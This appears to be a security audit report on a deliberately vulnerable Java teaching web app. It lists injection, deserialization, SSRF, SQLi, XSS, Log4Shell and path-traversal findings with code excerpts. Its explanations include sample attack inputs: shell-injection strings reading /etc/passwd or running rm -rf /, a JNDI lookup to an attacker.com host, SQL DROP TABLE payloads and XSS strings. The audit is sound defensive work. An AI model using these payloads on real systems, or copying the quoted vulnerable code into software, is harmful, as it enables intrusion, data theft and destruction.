
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Java RMI Registry Configuration

- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-523 (Unprotected Transport of Credentials) / CWE-284 (Improper Access Control)
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
```
- **Explanation**: The RMI registry is created on port 1099 without any access control or transport security. By default, `LocateRegistry.createRegistry` does not enforce authentication or encryption. An attacker with network access to this port can:
1. Enumerate and invoke exposed remote objects.
2. If the classpath of the RMI client/server is vulnerable to deserialization attacks (e.g., via gadget chains like Commons Collections), the unauthenticated RMI endpoint can be leveraged for Remote Code Execution (RCE).
3. Bind malicious objects to the registry if the registry allows re-binding or if the attacker can perform a MITM attack on the RMI communication.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `filepath` parameter is taken directly from user input and concatenated into a shell command string passed to `sh -c`. An attacker can inject arbitrary OS commands using shell metacharacters. For example, `?filepath=/tmp;cat /etc/passwd` or `?filepath=/tmp;rm -rf /` would execute the injected command with the server's privileges.

---

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
builder.redirectErrorStream(true);
Process process = builder.start();
```
- **Explanation**: The `Host` HTTP header is used without sanitization in a shell command. An attacker can send a crafted `Host` header such as `hacked;cat /etc/passwd` to achieve arbitrary command execution on the server. This is especially dangerous because the `Host` header is often overlooked in input validation and can be trivially set by any HTTP client.

---

### [HIGH] Bypassable Command Injection Filter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint relies on a blacklist-based `SecurityUtil.cmdFilter()` to sanitize input before passing it to a shell command. Blacklist-based command injection filters are routinely bypassable using techniques such as nested encoding, alternative shell metacharacters (`$()`, backticks, newlines `%0a`), or encoding tricks (e.g., `{cat,/etc/passwd}`, `$(cat /etc/passwd)`). The fundamental issue is that user input is still interpolated into a shell command string rather than using a safe approach (e.g., passing arguments as a list without `sh -c`).

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration – Reflected Origin with Credentials

- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint reflects the attacker-supplied `Origin` header directly into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials: true`. An attacker can host a malicious page that issues a cross-origin request to this endpoint; the browser will see the attacker's origin echoed back and allow the response (including cookies) to be read via JavaScript. This enables full theft of authenticated user data (PII returned in `info`) and any credentialed content from the application.

---

### [MEDIUM] CORS Wildcard Origin Exposure

- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *`, allowing any website to make cross-origin requests and read the response. While credentials (cookies) cannot be sent with a wildcard origin, any sensitive data returned (here, user PII) is accessible to any origin. If the response were to contain session-specific or sensitive data, this would constitute a data exposure vulnerability.

---

### [MEDIUM] CORS Misconfiguration – Missing Scheme in Allowed Origin

- **File**: `src/main/java/org/joychou/controller/Cors.java:53`
- **CWE**: CWE-346
- **Evidence**:
```java
@CrossOrigin(origins = {"joychou.org", "http://test.joychou.me"})
```
- **Explanation**: The origin `"joychou.org"` is specified without a URI scheme (`http://` or `https://`). Depending on the Spring version and the custom `CorsProcessor` implementation, this may cause the origin validation to be bypassed or behave unpredictably. An attacker could potentially register a domain or use origin-matching tricks to satisfy a malformed allowlist entry, gaining unauthorized cross-origin access to the endpoint's response.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization of User-Controlled Cookie

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint takes a user-supplied cookie, Base64-decodes it, and directly deserializes it using a standard `ObjectInputStream` without any class filtering or integrity verification (no HMAC/signature). An attacker can craft a malicious serialized object (e.g., using `ysoserial` with a Commons-Collections gadget chain) and send it via the cookie, achieving **Remote Code Execution** on the server.

---

### [CRITICAL] Jackson Deserialization with Default Typing Enabled

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `Jackson` endpoint enables `enableDefaultTyping()` on the Jackson `ObjectMapper` and then deserializes a user-supplied `payload` parameter. With default typing enabled, Jackson uses the `@class` property in JSON to instantiate arbitrary Java classes. An attacker can supply a crafted JSON payload referencing dangerous gadget classes (e.g., `com.sun.rowset.JdbcRowSetImpl` for JNDI injection) to achieve **Remote Code Execution**. This is a well-known Jackson deserialization vulnerability pattern (CVE-2017-7525 and related).

---

### [MEDIUM] Blacklist-Based Deserialization Filter Bypass

- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
        try {
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
            in.close();
        } catch (InvalidClassException e) {
            logger.info(e.toString());
            return e.toString();
        }
```
- **Explanation**: The `rememberMeBlackClassCheck` endpoint uses `AntObjectInputStream`, which relies on a **blacklist** of known-dangerous classes to prevent deserialization attacks. Blacklist-based protections are inherently fragile — new gadget chains are regularly discovered (e.g., across different library versions), and any class not on the blacklist can be exploited. An attacker who identifies a gadget class not in the blacklist can achieve **Remote Code Execution**. Additionally, the exception message is returned directly to the user, leaking internal class information that aids in crafting bypasses.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization of Untrusted Input (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
    @ResponseBody
    public String Deserialize(@RequestBody String params) {
        // 如果Content-Type不设置application/json格式，post数据会被url编码
        try {
            // 将post提交的string转换为json
            JSONObject ob = JSON.parseObject(params);
            return ob.get("name").toString();
        } catch (Exception e) {
            return e.toString();
        }
    }
```
- **Explanation**: The `Deserialize` endpoint takes raw, user-controlled HTTP POST body input (`params`) and passes it directly to `JSON.parseObject()`. Fastjson, when autoType is enabled (which is the default in many versions), processes the `@type` field in JSON to instantiate arbitrary Java classes. An attacker can craft a malicious JSON payload using known gadget chains (such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`, as demonstrated in the `main` method of the same file) to achieve **Remote Code Execution** on the server. The attacker simply sends a POST request to `/fastjson/deserialize` with a crafted `@type` payload to execute arbitrary system commands.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method uses `file.getOriginalFilename()` directly to construct the destination path without any sanitization. An attacker can supply a filename containing directory traversal sequences (e.g., `../../../../etc/cron.d/malicious` or `../webapp/ROOT/shell.jsp`). Since the path is resolved relative to `/tmp/`, the attacker can write arbitrary files to any location on the filesystem writable by the application user, potentially leading to remote code execution (e.g., by overwriting configuration files, deploying web shells, or writing to cron directories).

---

### [HIGH] Path Traversal in Picture Upload

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the `uploadPicture` method validates the file extension, MIME type, and image content, it still uses the unsanitized `multifile.getOriginalFilename()` to construct the final save path. An attacker can use a filename like `../../../../var/www/html/shell.jpg` to write the file outside the intended `/tmp/` directory. The extension whitelist check (`.jpg`) passes, but the file is written to an attacker-controlled location, enabling web shell deployment or overwriting critical files.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via Flash Attribute

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:65-66`
- **CWE**: CWE-79
- **Evidence**:
```java
redirectAttributes.addFlashAttribute("message",
        "You successfully uploaded '" + UPLOADED_FOLDER + file.getOriginalFilename() + "'");
```
- **Explanation**: The original filename from the user's upload is concatenated directly into a flash attribute message without any HTML encoding or sanitization. If the `uploadStatus` template renders this `message` attribute without proper escaping (which is common in Thymeleaf/JSP templates when using `th:utext` or unescaped output), an attacker can craft a filename containing JavaScript payloads (e.g., `<script>alert(1)</script>.jpg`) to achieve reflected XSS. The payload executes in the context of the victim's browser session.

---

### [MEDIUM] Reflected Cross-Site Scripting (XSS) in Response Body

- **File**: `src/main/java/org/joychou/controller/FileUpload.java:154`
- **CWE**: CWE-79
- **Evidence**:
```java
return String.format("You successfully uploaded '%s'", filePath);
```
- **Explanation**: The `uploadPicture` method returns a response string that includes the user-supplied filename (via `filePath`) without any output encoding. Since the method is annotated with `@ResponseBody`, the string is returned directly in the HTTP response body. If the `Content-Type` is interpreted as `text/html` by the browser (which can happen depending on content negotiation or missing headers), an attacker can inject HTML/JavaScript through a crafted filename such as `<img src=x onerror=alert(1)>.jpg`, achieving XSS.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via JWT Claim

- **File**: `src/main/java/org/joychou/controller/Jwt.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `nickname` variable is extracted from the `USER_COOKIE` JWT and returned directly in the HTTP response without any output encoding or sanitization. An attacker who can influence the content of the JWT (e.g., by forging a token if the signing key is weak, or if the application allows user-controlled claims) can inject malicious JavaScript into the response. If the browser interprets the response as HTML (which can happen due to content-type sniffing or if the response is rendered in an HTML context), the script will execute, leading to a Reflected XSS vulnerability.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI Injection via Log4j (CVE-2021-44228)

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:20
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-20 (Improper Input Validation)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` parameter is taken directly from the HTTP request (via query string or form body) and passed unsanitized to `logger.error()`. If the application uses a vulnerable version of Log4j2 (< 2.15.0), an attacker can supply a JNDI lookup string such as `${jndi:ldap://attacker.com/exploit}` as the `token` value. Log4j2 will resolve this expression, triggering a connection to the attacker-controlled LDAP/RMI server, which can return a malicious Java class. This leads to **remote code execution (RCE)** on the server. The comment on line 14 even documents the attack URL, confirming this is a known-vulnerable pattern. The attacker needs only a single HTTP GET request to achieve full server compromise.

### [MEDIUM] Reflected Cross-Site Scripting (XSS)

- **File**: `src/main/java/org/joychou/controller/Log4j.java`:21
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
return token;
```
- **Explanation**: The `token` parameter is returned directly in the HTTP response body without any output encoding or sanitization. Since this is a `@RestController`, the response is served with a `Content-Type` that may be interpreted as HTML by some browsers (especially if content negotiation is not strictly enforced or if a `Content-Type: text/html` is negotiated). An attacker can craft a URL like `/log4j?<script>alert(document.cookie)</script>` to execute arbitrary JavaScript in the victim's browser, enabling session hijacking, credential theft, or actions performed on behalf of the user.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal in `/path_traversal/vul` endpoint

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
- **Explanation**: The `filepath` parameter is taken directly from user input and passed to `getImgBase64()` without any validation or sanitization. An attacker can use directory traversal sequences (e.g., `../../../../../etc/passwd`) to read arbitrary files from the server's filesystem. The file contents are returned as a Base64-encoded string, making exfiltration trivial. This allows reading sensitive files such as `/etc/passwd`, application configuration files, source code, SSH keys, or any other file readable by the application's process user.

### [MEDIUM] Path Traversal bypass in `/path_traversal/sec` via filter evasion

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:30`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/sec")
public String getImageSec(String filepath) throws IOException {
    if (SecurityUtil.pathFilter(filepath) == null) {
        logger.info("Illegal file path: " + filepath);
        return "Bad boy. Illegal file path.";
    }
    return getImgBase64(filepath);
}
```
- **Explanation**: While this endpoint attempts to validate the path via `SecurityUtil.pathFilter()`, the underlying `getImgBase64()` method still uses the raw user-supplied `filepath` without canonicalization (e.g., `File.getCanonicalPath()`). Depending on the implementation of `pathFilter`, bypasses are possible using techniques such as URL encoding (`%2e%2e%2f`), double encoding, null byte injection, or OS-specific path separators. The lack of canonical path validation means the defense relies entirely on a single filter function that may be incomplete.

### [LOW] Sensitive information disclosure via application logs

- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:40`
- **CWE**: CWE-532
- **Evidence**:
```java
logger.info("Working directory: " + System.getProperty("user.dir"));
logger.info("File path: " + imgFile);
```
- **Explanation**: The application logs the server's working directory and the user-supplied file path on every request. If log files are accessible (e.g., through a misconfigured log viewer, log injection, or another vulnerability), an attacker can learn the server's directory structure to craft more effective path traversal attacks. Additionally, logging unsanitized user input can enable log injection attacks (CWE-117) if the log format is not properly escaped.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] QLExpress Expression Language Injection (RCE)

- **File**: `src/main/java/org/joychou/controller/QLExpress.java`:22
- **CWE**: CWE-95 (Eval Injection) / CWE-94 (Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `ExpressRunner.execute()` without any sanitization, validation, or security restrictions. An attacker can submit arbitrary QLExpress expressions in the request body to achieve **Remote Code Execution**. As demonstrated in the code comments (lines 16–18), an attacker can use `java.net.URLClassLoader` to load and instantiate arbitrary remote classes, or execute system commands. The `ExpressRunner` is created with default settings, meaning no method restrictions or security policies are enforced, allowing full access to the Java runtime environment.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter from the HTTP request is passed directly to `Runtime.exec()` without any sanitization or allowlist validation. An attacker can execute arbitrary operating system commands on the server with the privileges of the application process, leading to full system compromise.

### [CRITICAL] OS Command Injection via `ProcessBuilder`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is passed directly into a shell execution array (`/bin/sh -c`). This allows an attacker to inject and execute arbitrary shell commands on the underlying host.

### [CRITICAL] Server-Side Request Forgery (SSRF) and RCE via Script Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsurl` parameter is directly interpolated into a JavaScript `load()` command which is then evaluated. An attacker can supply a URL pointing to a malicious JavaScript file hosted on an external server. Since the Nashorn engine (or similar) often has access to Java classes, the loaded script can execute arbitrary Java code (e.g., `java.lang.Runtime.getRuntime().exec(...)`), leading to Remote Code Execution.

### [CRITICAL] Remote Code Execution via Unsafe YAML Deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: The `content` parameter is deserialized using `Yaml.load()` without restricting the types that can be instantiated. An attacker can craft a malicious YAML payload (using tags like `!!javax.script.ScriptEngineManager`) that forces the application to download and execute arbitrary code during the deserialization process.

### [CRITICAL] Remote Code Execution via Groovy Script Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` parameter is passed directly to `GroovyShell.evaluate()`. This allows an attacker to submit and execute arbitrary Groovy code on the server. Since Groovy is fully compatible with Java, this results in immediate and unrestricted Remote Code Execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC Statement

- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without any sanitization or parameterization. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`) to dump all records, bypass authentication, or execute destructive commands. The query results—including usernames and passwords—are returned directly to the attacker in the HTTP response.

---

### [CRITICAL] SQL Injection via Improper PreparedStatement Usage

- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built via string concatenation *before* being passed to `prepareStatement()`. This completely defeats the purpose of parameterized queries. The `username` input is injected directly into the SQL string, allowing an attacker to perform SQL injection (e.g., `' OR '1'='1`). The results (including passwords) are returned in the response.

---

### [CRITICAL] SQL Injection via MyBatis `${}` Interpolation (vuln01)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The `username` parameter is passed to a MyBatis mapper method (`findByUserNameVuln01`) that, based on the naming convention and the documented example (`'joychou' or '1'='1`), uses `${}` interpolation in the XML mapper instead of `#{}` parameterized binding. This allows an attacker to inject arbitrary SQL through the `username` parameter, with the full user list (including passwords) returned in the JSON response.

---

### [CRITICAL] SQL Injection via MyBatis `${}` Interpolation (vuln02)

- **File**: `src/main/java/org/joychou/controller/SQLI.java:192`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Similar to vuln01, the `username` parameter is passed to a MyBatis mapper that uses `${}` interpolation (as documented: `'%joychou' or '1'='1%'`). An attacker can break out of the LIKE clause and inject arbitrary SQL. The full result set including sensitive data is returned.

---

### [CRITICAL] SQL Injection via MyBatis ORDER BY `${}` Interpolation

- **File**: `src/main/java/org/joychou/controller/SQLI.java:202`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed directly to a MyBatis mapper that uses `${}` interpolation in the ORDER BY clause (as documented: `order by id desc-- asc`). Since ORDER BY clauses cannot use `#{}` placeholders, the `${}` interpolation allows an attacker to inject arbitrary SQL (e.g., `id; DROP TABLE users--`). This is a well-known MyBatis injection vector.

---

### [MEDIUM] Sensitive Data (Passwords) Exposed in HTTP Response

- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: Multiple endpoints (`/jdbc/vuln`, `/jdbc/sec`, `/jdbc/ps/vuln`) retrieve and return user passwords directly in the HTTP response body. Even in the "secure" endpoint (`/jdbc/sec`), passwords are exposed. This violates the principle of data minimization and exposes credential material to anyone who can reach these endpoints.

---

### [LOW] Database Credentials Injected via Spring Configuration Properties

- **File**: `src/main/java/org/joychou/controller/SQLI.java:33`
- **CWE**: CWE-522
- **Evidence**:
```java
@Value("${spring.datasource.url}")
private String url;

@Value("${spring.datasource.username}")
private String user;

@Value("${spring.datasource.password}")
private String password;
```
- **Explanation**: Database credentials are injected directly into the controller and used to create raw JDBC connections outside of a connection pool. If the application properties file is committed to version control or exposed, credentials are leaked. Additionally, managing connections manually (without pooling) can lead to connection leaks on unhandled exceptions, as `con.close()` is not in a `finally` block.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via `URLConnection`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The endpoint accepts a user-supplied `url` parameter and passes it directly to `HttpUtils.URLConnection` without any validation or allow-listing. An attacker can supply arbitrary URLs (e.g., `file:///etc/passwd`, internal service endpoints like `http://169.254.169.254/latest/meta-data/`) to read local files or scan/access internal network resources.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `HttpURLConnection`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtils.HttpURLConnection` without any security checks. An attacker can use this to make requests to internal services or read local files, bypassing network-level access controls.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) and Arbitrary File Read via `openStream`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }
```
- **Explanation**: The endpoint takes a user-supplied URL, opens a stream to it, and writes the content directly to the HTTP response. There is no validation of the URL scheme or destination. An attacker can use `file:///etc/passwd` to read arbitrary files from the server, or target internal network services. The file content is streamed back to the attacker.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `HttpAsyncClients`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The user-supplied `url` is passed directly to `HttpUtils.HttpAsyncClients` without any validation. This allows an attacker to perform SSRF attacks against internal services or read local resources.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `RestTemplate` (vuln1)

- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttpBanRedirects` without validation. Although redirects are banned, the attacker can still directly target internal services or cloud metadata endpoints.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via `RestTemplate` (vuln2)

- **File**: `src/main/java/org/joychou/controller/SSRF.java:285`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttp` without any validation. This allows SSRF attacks including redirect following, making it even more dangerous than the `vuln1` variant.

---

### [CRITICAL] Server-Side Request Forgery (SSRF) via Hutool `HttpUtil`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The user-supplied `url` is passed directly to `HttpUtil.get()` from the Hutool library without any validation. An attacker can target internal services, cloud metadata endpoints, or other internal resources.

---

### [MEDIUM] DNS Rebinding SSRF via TTL Manipulation

- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: While `SecurityUtil.checkSSRFWithoutRedirect` performs a check, the code sets `networkaddress.cache.negative.ttl` to `0`, which disables DNS caching. This enables a DNS rebinding attack: the first DNS resolution passes the security check (resolving to a safe IP), but a second resolution (during the actual HTTP request) resolves to an internal IP. Additionally, the global JVM security property is modified, which could affect other parts of the application.

---

### [MEDIUM] HTTP Response Header Injection via `content-disposition`

- **File**: `src/main/java/org/joychou/controller/SSRF.java:125`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `downLoadImgFileName` is derived from the user-supplied `url` without sanitization. If `WebUtils.getNameWithoutExtension` or `WebUtils.getFileExtension` do not strip special characters, an attacker could inject CRLF characters (`\r\n`) into the URL to perform HTTP response header injection, potentially leading to response splitting or XSS via injected headers.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution

- **File**: `src/main/java/org/joychou/controller/SSTI.java`:37
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
